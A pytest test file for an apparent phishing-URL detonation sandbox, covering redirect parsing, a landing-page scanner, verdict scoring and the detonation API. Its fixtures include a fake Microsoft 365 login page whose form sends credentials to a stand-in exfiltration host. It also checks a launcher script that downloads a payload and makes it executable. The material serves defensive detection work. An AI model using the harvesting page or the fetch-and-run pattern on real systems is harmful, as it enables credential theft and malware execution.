"""Unit and Integration Tests for URL & Web Phishing Detonation Engine."""

import io
import shutil
import subprocess
import tempfile
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
from httpx import ASGITransport, AsyncClient

from app.analysis.ioc import extract_iocs_from_session
from app.analysis.phishing import (
    RedirectHop,
    generate_url_launcher_script,
    parse_http_redirect_headers,
    scan_landing_page,
)
from app.analysis.verdict import calculate_verdict
from app.api.sessions import set_manager
from app.hypervisor.models import OSProfile, SessionConfig, SessionState
from app.hypervisor.overlay import enforce_base_image_readonly
from app.hypervisor.session_manager import HypervisorSession, SessionManager
from app.main import app


def test_generate_url_launcher_script():
    """Verify generated guest launcher shell script contains required cURL/Wget commands and payload staging."""
    target_url = "http://phish-login.corp/login.aspx?token=12345"
    script = generate_url_launcher_script(target_url, client_mode="headless_curl")

    assert "#!/bin/sh" in script
    assert target_url in script
    assert "curl -k -sL -D /tmp/http_headers.txt" in script
    assert "Mozilla/5.0" in script
    assert "/tmp/landing.html" in script
    assert "/tmp/downloaded_payload.bin" in script
    assert "chmod +x /tmp/downloaded_payload.bin" in script


def test_parse_http_redirect_headers():
    """Verify parsing multi-hop redirect chains from cURL -D header trace."""
    raw_headers = """HTTP/1.1 302 Found
Location: http://redirector-gate.net/step2
Server: nginx/1.18.0
Content-Length: 0

HTTP/1.1 301 Moved Permanently
Location: https://final-phish.xyz/portal/login
Server: Apache/2.4.41
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Server: Apache/2.4.41
"""
    hops = parse_http_redirect_headers(raw_headers)
    assert len(hops) == 2

    assert hops[0].hop == 1
    assert hops[0].status_code == 302
    assert hops[0].location == "http://redirector-gate.net/step2"
    assert hops[0].server == "nginx/1.18.0"

    assert hops[1].hop == 2
    assert hops[1].status_code == 301
    assert hops[1].location == "https://final-phish.xyz/portal/login"
    assert hops[1].server == "Apache/2.4.41"


def test_scan_landing_page_credential_harvest():
    """Verify DOM scanner flags password inputs, external form action, and brand impersonation."""
    html_sample = """<!DOCTYPE html>
<html>
<head>
  <title>Microsoft OneDrive - Sign in to your account</title>
</head>
<body>
  <div class="login-box">
    <h2>Sign in with your Microsoft 365 Account</h2>
    <form action="https://evil-exfil-sink.ru/collect.php" method="POST">
      <input type="text" name="email" placeholder="Email address" />
      <input type="password" name="password" placeholder="Password" />
      <button type="submit">Sign in</button>
    </form>
  </div>
</body>
</html>"""

    headers = """HTTP/1.1 302 Found
Location: https://evil-phish-domain.com/login

HTTP/1.1 200 OK
Content-Type: text/html
"""

    res = scan_landing_page(
        html_content=html_sample,
        headers_text=headers,
        target_url="https://evil-phish-domain.com/login",
    )

    assert res.is_phishing is True
    assert res.score >= 70
    assert res.has_password_input is True
    assert res.has_external_form is True
    assert "Phishing.CredentialHarvest" in res.threat_tags
    assert "Phishing.BrandImpersonation.Microsoft" in res.threat_tags
    assert "Phishing.ExternalDataRoute" in res.threat_tags
    assert "T1566.002" in res.mitre_techniques
    assert "T1056.003" in res.mitre_techniques
    assert len(res.extracted_forms) == 1
    assert res.extracted_forms[0]["action"] == "https://evil-exfil-sink.ru/collect.php"
    assert res.extracted_forms[0]["method"] == "POST"


def test_scan_landing_page_clean():
    """Verify benign landing page is marked clean without false positive threat flags."""
    clean_html = """<!DOCTYPE html>
<html>
<head><title>Documentation - Open Source Guide</title></head>
<body>
  <h1>Welcome to the documentation</h1>
  <p>Learn how to use our open-source tools safely.</p>
</body>
</html>"""

    res = scan_landing_page(
        html_content=clean_html,
        headers_text="HTTP/1.1 200 OK\r\n\r\n",
        target_url="http://docs.example.org",
    )

    assert res.is_phishing is False
    assert res.score == 0
    assert res.has_password_input is False
    assert res.has_external_form is False
    assert len(res.threat_tags) == 0


def test_calculate_verdict_with_phishing():
    """Verify calculate_verdict incorporates phishing findings, elevating score and MITRE techniques."""
    html_sample = '<html><title>Office 365</title><form><input type="password"/></form></html>'
    phish_res = scan_landing_page(html_sample, target_url="http://fake-office.com")

    verdict = calculate_verdict(
        events=[],
        network_sinks=[],
        static_result=None,
        phishing_result=phish_res,
    )

    assert verdict.verdict == "MALICIOUS"
    assert verdict.score >= 60
    assert any("CredentialHarvest" in sig for sig in verdict.detectedSignatures)
    assert any(tech["id"] == "T1566.002" for tech in verdict.mitreTechniques)
    assert any(tech["id"] == "T1056.003" for tech in verdict.mitreTechniques)


def test_scan_web_landing_in_session():
    """Verify HypervisorSession.scan_web_landing processes HTML and synthesizes redirect hops."""
    with tempfile.TemporaryDirectory() as tmpdir:
        tmp_path = Path(tmpdir)
        cfg = SessionConfig(
            session_id="test_phish_sess",
            custom_sessions_dir=tmp_path,
        )
        session = HypervisorSession(
            config=cfg,
            vnc_display=25,
            ws_port=6095,
            base_sessions_dir=tmp_path,
        )
        session.target_url = "http://initial-url.com/entry"

        headers_text = """HTTP/1.1 302 Found
Location: http://landing-url.com/login.php

HTTP/1.1 200 OK
"""
        html_bytes = b'<html><title>Login</title><input type="password"/></html>'

        session.scan_web_landing(html_bytes, headers_str=headers_text)

        assert session.phishing_result is not None
        assert session.phishing_result.is_phishing is True
        assert len(session.network_sinks) == 1
        assert session.network_sinks[0].request == "http://landing-url.com/login.php"
        assert session.network_sinks[0].status == "sinked"
        assert "302" in session.network_sinks[0].response

        # Test IOC extraction includes target URL and redirect sink
        bundle = extract_iocs_from_session(session)
        net_urls = [n.value for n in bundle.network if n.type == "url"]
        assert "http://initial-url.com/entry" in net_urls
        assert "http://landing-url.com/login.php" in net_urls


@pytest.fixture
def temp_url_detonate_env():
    """Create isolated test environment with temporary directory and mock base image."""
    tmpdir = Path(tempfile.mkdtemp(prefix="malvim_test_url_"))
    base_img = tmpdir / "base_linux.qcow2"

    subprocess.run(
        ["qemu-img", "create", "-f", "qcow2", str(base_img), "50M"],
        check=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    enforce_base_image_readonly(base_img)

    manager = SessionManager(sessions_dir=tmpdir / "sessions")
    set_manager(manager)

    yield tmpdir, base_img, manager
    shutil.rmtree(tmpdir, ignore_errors=True)


@pytest.mark.asyncio
async def test_api_detonate_url_endpoint_invalid_scheme(temp_url_detonate_env):
    """Verify POST /api/v1/sessions/detonate_url rejects non-HTTP(S) schemes."""
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as client:
        resp = await client.post(
            "/api/v1/sessions/detonate_url",
            data={"url": "ftp://malicious.com/payload.exe"},
        )
        assert resp.status_code == 400
        assert "Invalid URL scheme" in resp.json()["detail"]


@pytest.mark.asyncio
async def test_api_detonate_url_endpoint_lifecycle(temp_url_detonate_env):
    """Verify POST /api/v1/sessions/detonate_url accepts URL, stages harness, and returns session."""
    tmpdir, base_img, manager = temp_url_detonate_env
    transport = ASGITransport(app=app)

    with (
        patch.dict("app.api.sessions.OS_BASE_IMAGES", {OSProfile.LINUX_ALPINE: base_img}),
        patch.object(HypervisorSession, "spawn", new_callable=AsyncMock) as mock_spawn,
    ):
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            resp = await client.post(
                "/api/v1/sessions/detonate_url",
                data={
                    "url": "http://192.168.100.2:8080/login.php",
                    "os_profile": "linux_alpine",
                    "timeout_sec": 60,
                    "client_mode": "headless_curl",
                    "enable_network": "true",
                },
            )

            assert resp.status_code == 201
            data = resp.json()
            assert data["status"] == "detonating"
            assert data["target_url"] == "http://192.168.100.2:8080/login.php"
            assert data["client_mode"] == "headless_curl"
            assert data["sample_metadata"]["architecture"] == "Web URL"
            assert data["sample_metadata"]["mime_type"] == "text/uri-list"
            assert mock_spawn.called

            # Check that url_launcher.sh was created on disk
            session_id = data["session_id"]
            session = manager.get_session(session_id)
            assert session is not None
            launcher_file = session.session_dir / "url_launcher.sh"
            assert launcher_file.exists()
            assert b"http://192.168.100.2:8080/login.php" in launcher_file.read_bytes()
